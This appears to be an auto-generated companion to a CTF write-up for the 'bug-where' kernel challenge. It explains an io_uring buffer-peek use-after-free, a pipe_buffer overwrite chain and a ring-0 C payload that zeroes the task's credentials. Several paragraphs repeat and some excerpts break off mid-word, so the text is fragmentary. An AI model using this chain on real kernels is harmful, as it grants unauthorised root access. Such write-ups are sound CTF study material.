# bug-where — BlackHat MEA Quals 2026 (pwn, kernel)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE9D3129AFFE15A0`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/bug-where/README.md
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/bug-where/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Unknown
**Difficulty:** 

## Description

app-run makes it a disk, not a file: Inside the guest that is /dev/sda, mode 0600 root-only. There is nothing to read on the host side and no shared filesystem: root in the guest is the whole task, and a VM escape is not the intended path (see §2.2). Also note -cpu qemu64, -accel tcg and -append "... kaslr" — these three decide the entire exploitation strategy later.

## Concept

app-run makes it a disk, not a file: Inside the guest that is /dev/sda, mode 0600 root-only. There is nothing to read on the host side and no shared filesystem: root in the guest is the whole task, and a VM escape is not the intended path (see §2.2). Also note -cpu qemu64, -accel tcg and -append "... kaslr" — these three decide the entire exploitation strategy later.

## Objective

Reproduce the documented solution for bug-where — BlackHat MEA Quals 2026 (pwn, kernel) and recover the flag.

## Prerequisites

- Install: pip install pwntools # only dependency

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1.2 Where the flag lives
- 2.1 Reference build and full binary diff
- 2.2 The QEMU patch is a hint, not just hardening
- 2.3 Mitigations, measured in the guest

## Tools

python, pwntools, objdump, strings, file, docker

## Phases

### flag_recovery: 1.2 Where the flag lives

app-run makes it a disk, not a file: Inside the guest that is /dev/sda, mode 0600 root-only. There is nothing to read on the host side and no shared filesystem: root in the guest is the whole task, and a VM escape is not the intended path (see §2.2). Also note -cpu qemu64, -accel tcg and -append "... kaslr" — these three decide the entire exploitation strategy later.

```bash
dd if=/dev/zero of=/tmp/flag.raw bs=1M count=1
printf '%s\n' "${DYN_FLAG}" | dd of=/tmp/flag.raw conv=notrunc
chmod 0600 /tmp/flag.raw
exec qemu-system-x86_64 -m 128M ... -drive "file=/tmp/flag.raw,format=raw,if=ide,index=1" ...
```

### analysis: 2.1 Reference build and full binary diff

kernel.config says Linux/x86 7.2.0-rc3. v7.2-rc3 is a real upstream tag (a13c140cc289…, 2026-07-12); the image was built 2026-07-15. Consistent. Rebuilt v7.2-rc3 with the shipped config inside ubuntu:24.04 to match the toolchain byte-for-byte (gcc 13.3.0-6ubuntu2~24.04.1, GNU ld 2.42 — identical banner strings), then extracted the target with scripts/extract-vmlinux and recovered 219,630 symbols from kallsyms (CONFIG_KALLSYMS_ALL=y). Compared every section. Identical byte-for-byte: .altinstructi

Documented artifact:
@ 0xffffffff813b6b43   cpuset_update_tasks_nodemask+0x73
  clean : lea 0x108(%rbp),%r13      ; &cs->mems_allowed
  target: lea 0x118(%rbp),%r13      ; &cs->effective_mems

### analysis: 2.2 The QEMU patch is a hint, not just hardening

qemu-hardening.patch does two things. It adds a KASLR oracle. 0F 18 /r is re-decoded as a real instruction: From ring 3, prefetch [kernel_addr] resolves with the kernel MMU index and takes visibly different time depending on whether the address is mapped, without faulting — a deterministic, TCG-implemented EntryBleed (CVE-2022-4543). The author is saying *KASLR is meant to be defeatable*. It closes VM escapes. switch_tss_ra(), helper_ljmp_protected(), helper_lcall_protected(), helper_ret_protect

```c
void helper_prefetch(CPUX86State *env, target_ulong addr) {
    int mmu_idx = cpu_mmu_index_kernel(env);              /* KERNEL mmu index! */
    (void)probe_access_flags(env, addr, 1, MMU_DATA_LOAD, mmu_idx, true, &host, GETPC());
    if (host) __builtin_prefetch(host, 0, 0);             /* fast  */
    else      for (unsigned i = 0; i < 256; i++) delay += i;  /* slow */
}
```

### analysis: 2.3 Mitigations, measured in the guest

No SMEP/SMAP is the decisive one: a fake struct in userspace is directly usable as a kernel object, and ret2usr is on the table. Read together — io_uring_disabled=0, a 200k fd budget, mqueue mounted, MEMCG off, and the three standard surfaces deleted — the intended surface is io_uring.

```bash
/proc/cpuinfo flags: nx pti          <-- NO SMEP, NO SMAP (-cpu qemu64)
kptr_restrict=0, dmesg_restrict=1, unprivileged_userfaultfd=0
/proc/sys/kernel/io_uring_disabled=0, ulimit -n = 200000, /dev/mqueue mounted
```

### analysis: 3. Finding the bug

The tree is huge; the trick is to narrow the audit to what actually changed. Fetch v7.1's io_uring/ and diff it against the shipped tree: the entire 7.2 merge window for that subsystem is only ~858 inserted lines. One of the hunks is in kbuf.c, and it is the bug: v7.1 dropped the *previous* array when replacing it. v7.2-rc3 moved that kfree onto the success path — where it frees the array it just filled and is about to return. And KBUF_MODE_FREE is set by io_send_select_buffer() / io_recv_buf_se

```c
static int io_ring_buffers_peek(struct io_kiocb *req, struct buf_sel_arg *arg,
                                struct io_buffer_list *bl)
{
	struct iovec *org_iovs = arg->iovs;
	...
	if (arg->mode & KBUF_MODE_EXPAND && nr_avail > nr_iovs && arg->max_len) {
		iov = kmalloc_objs(struct iovec, nr_avail);
		if (unlikely(!iov))
			return -ENOMEM;
		arg->iovs = iov;          /* v7.1 freed the OLD array HERE */
		nr_iovs = nr_avail;
	}
	...fill arg->iovs from the provided-buffer ring...
	if (arg->mode & KBUF_MODE_FREE)
		kfree(arg->iovs);         /* v7.2-rc3 frees it HERE instead */
	return iov - arg->iovs;
}
```

**Expected:** BUG kmalloc-part-05-128 (Not tainted): Object already free

### analysis: 4. The primitive

This is much better than a plain double free. peek() writes the array from the provided-buffer ring *before* freeing it, and each entry is {u64 iov_base, size_t iov_len} copied verbatim from io_uring_buf.addr/.len: Two knobs make it surgical: 1. You choose the size class. The array is kmalloc(nr_bufs * 16), so publishing *n* buffers targets kmalloc-16n. Doing the alloc and the free inside one peek() call leaves the object on the per-cpu slab, at the head of the freelist — the very next allocatio

Documented artifact:
off 16*i     <- buf[i].addr    (arbitrary u64, must pass access_ok)
off 16*i+8   <- buf[i].len     (u32, zero-extended)

**Expected:** returns -EFAULT without the kfree — while the earlier entries are already written.

### analysis: 4. The primitive (command 2)

This is much better than a plain double free. peek() writes the array from the provided-buffer ring *before* freeing it, and each entry is {u64 iov_base, size_t iov_len} copied verbatim from io_uring_buf.addr/.len: Two knobs make it surgical: 1. You choose the size class. The array is kmalloc(nr_bufs * 16), so publishing *n* buffers targets kmalloc-16n. Doing the alloc and the free inside one peek() call leaves the object on the per-cpu slab, at the head of the freelist — the very next allocatio

```c
if (unlikely(!access_ok(iov->iov_base, len))) {
	if (arg->iovs != org_iovs) kfree(arg->iovs);
	return -EFAULT;
}
```

**Expected:** returns -EFAULT without the kfree — while the earlier entries are already written.

### exploitation: 5. The exploit chain

struct pipe_buffer is {page, offset, len, ops, flags, private} with vanilla layout (RANDSTRUCT_NONE), so entry 1's iov_base lands exactly on bufs[0].ops at offset 16. The alignment is free.

Documented artifact:
1. peek() expands 1 -> 4, then 4 -> 64 iovecs.  The second expansion kmalloc()s
    1024 bytes and the buggy tail kfree()s it in the same call: head of the
    per-cpu freelist, with kmsg->vec.iovec still pointing at it.

 2. pipe()  ->  alloc_pipe_info() takes it for the pipe_buffer array
    (16 * sizeof(struct pipe_buffer) = 16 * 40 = 640  ->  kmalloc-1024).

 3. A 3-buffer bundle writes into the (now live) pipe_buffer array:
       addr[0] = bufmem            len[0] = 1     -> bufs[0].page
       addr[1] = fake_ops          len[1] = 0     -> bufs[0].ops   (offset 16)
       addr[2] = 0xffff888000...   len[2] = 0     -> access_ok fails, -EFAULT
    fake_ops is a fake pipe_buf_operations in USER memory -- access_ok passes
    precisely because it is a user address.

 4. close(pipe)  ->  free_pipe_info()  ->  ops->release(pipe, buf)
    ->  our function, executing in ring 0 (no SMEP on -cpu qemu64).

 5. KASLR comes free from our own return address.
 6. Zero the cred, open("/dev/sda"), print the flag.

### analysis: 5.1 The ring-0 payload

Three details worth calling out: KASLR for free. We never need the prefetch oracle of §2.2: free_pipe_info's indirect ops->release call sits at 0xffffffff8151aa68, so the return address on our own stack is …aa6d. KASLR slides in 2 MiB units, so slide = (ra & ~0x1fffff) - (RA & ~0x1fffff) is exact. Percpu is %gs:, so current is %gs:(current_task + slide) — no percpu-offset lookup needed. Both current_task and the task_struct->cred offset (0x7c8) are read straight out of the shipped vmlinux, so no

```c
#define CURRENT_TASK       0xffffffff83c92018UL   /* nm: current_task       */
#define RA_FREE_PIPE_INFO  0xffffffff8151aa6dUL   /* insn after ops->release */
#define TASK_CRED 0x7c8                           /* commit_creds: mov [r12+0x7c8],rbx */

static void __attribute__((noinline)) kpwn(void *p, void *b)
{
	unsigned long ra = (unsigned long) __builtin_return_address(0);
	unsigned long slide, ct, task;
	unsigned int *cred;
	int i;

	slide = (ra & ~0x1fffffUL) - (RA_FREE_PIPE_INFO & ~0x1fffffUL);
	ct = CURRENT_TASK + slide;
	asm volatile ("movq %%gs:(%1), %0" : "=r" (task) : "r" (ct));
	if ((task >> 48) != 0xffff) return;
	cred = *(unsigned int **)(task + TASK_CRED);
	if (((unsigned long) cred >> 48) != 0xffff) return;
	for (i = 2; i < 10; i++) cred[i] = 0;   /* uid, gid, suid, sgid, euid, egid, fsuid, fsgid */
	pwned = 1;
}
```

**Expected:** return address on our own stack is …aa6d.

### flag_recovery: 8. Getting the flag again

The port is the only thing to change. On success: Expect roughly 8 connections (§6), i.e. ~10 minutes. Instances tend to expire after 10–15 minutes, so if the log shows a run of connection errors, spawn a fresh instance and restart — that is instance death, not exploit failure.

```bash
pip install pwntools     # only dependency

cd /home/jilani/Desktop/blackhat-mea-quals-2026/pwn/bug-where.tar.gz/bug-where
python3 solution/remote.py HOST=tcp.flagyard.com PORT=
```

**Expected:** [+] attempt 0: <REDACTED_FLAG>

[*] FLAG: <REDACTED_FLAG>

**Fallback:** if the log shows a run of connection errors, spawn a fresh instance and restart — that is instance death, not exploit failure.

### analysis: 8.1 Local reproduction

run.sh builds an initramfs with the given binary as /exp, runs it as uid 1337 exactly like the target, and attaches a fake flag.raw as /dev/sda. It expects the scratch lab at ~/.cache/bugwhere/lab (root/ skeleton + flag.raw); local QEMU is 10.2 so it uses -machine pc instead of pc-i440fx-11.0, and it has no patched prefetch — which is why the exploit deliberately avoids needing the KASLR oracle. Run one at a time: concurrent runs clobber the shared initramfs.

```bash
solution/run.sh solution/rexp              # nokaslr
solution/run.sh solution/rexp "kaslr"      # as deployed
```

## Lessons Learned

- Prove the binary is stock before hunting for an injected bug.
- A full section-by-section rebuild diff cost time but removed an entire class of dead ends — and it correctly labelled the one real instruction difference as an upstream commit and a decoy.
- Narrow the audit with a version diff.
- The whole 7.2 merge window for io_uring/ is ~858 lines.
- Reading that is tractable; reading io_uring/ is not.
- The QEMU diff simultaneously *gave* a KASLR oracle and *removed* the escape paths — it was a map of the intended solution.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/bug-where/README.md`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/bug-where/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
